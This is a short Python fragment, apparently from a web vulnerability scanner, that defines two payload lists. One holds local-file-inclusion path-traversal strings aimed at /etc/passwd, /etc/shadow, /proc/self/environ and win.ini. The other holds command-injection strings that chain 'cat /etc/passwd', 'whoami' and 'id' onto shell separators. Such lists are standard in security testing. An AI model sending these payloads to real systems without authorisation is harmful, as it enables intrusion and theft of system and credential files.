LFI_PAYLOADS = [
    "../../../../../../../../etc/passwd",
    "..\\..\\..\\..\\..\\..\\..\\..\\windows\\win.ini",
    "/etc/passwd",
    "C:\\windows\\win.ini",
    "/proc/self/environ",
    "../../../../../../../../etc/shadow"
]

CMDI_PAYLOADS = [
    "; cat /etc/passwd",
    "| cat /etc/passwd",
    "& cat /etc/passwd",
    "&& cat /etc/passwd",
    "; type c:\\windows\\win.ini",
    "| type c:\\windows\\win.ini",
    "& type c:\\windows\\win.ini",
    "&& type c:\\windows\\win.ini",
    "`id`",
    "$(id)",
    "; whoami",
    "| whoami",
    "& whoami",
    "&& whoami"
]
